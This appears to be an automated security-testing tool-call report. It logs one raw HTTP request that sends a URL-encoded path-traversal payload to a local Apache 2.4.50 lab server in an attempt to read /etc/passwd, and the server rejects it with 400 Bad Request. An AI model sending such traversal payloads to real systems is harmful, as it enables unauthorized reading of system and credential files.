# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: traversal_icons_single_encode
- **Call ID**: 3KZ4TQJRX21H1Kfoya5Np1gVnRq

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
packet: |
    GET /icons/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1
    Host: 127.0.0.1:32809
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
    Accept: */*
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [GET] http://127.0.0.1:32809/icons/.%2e/.%2e/.%2e/.%2e/etc/passwd (https=false)
[info] request packet (219 bytes):
GET /icons/.%2e/.%2e/.%2e/.%2e/etc/passwd HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Accept: */*


[info] remote 127.0.0.1:32809 is open
[info] dns: 84ns, connect: 300.728µs, server: 1.294868ms, total: 2.03124ms
[info] response: HTTP/1.1 400 Bad Request (body size: 226)
[info] request packet [size:219] saved to /home/djx/yakit-projects/temp/http-request-1814089151.txt
[info] response packet [size:406] saved to /home/djx/yakit-projects/temp/http-response-741474100.txt
[info] response packet (406 bytes):
HTTP/1.1 400 Bad Request
Date: Tue, 08 Dec 2026 20:49:23 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 226

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>400 Bad Request</title>
</head><body>
<h1>Bad Request</h1>
<p>Your browser sent a request that this server could not understand.<br />
</p>
</body></html>

``````````

## STDERR

(empty)
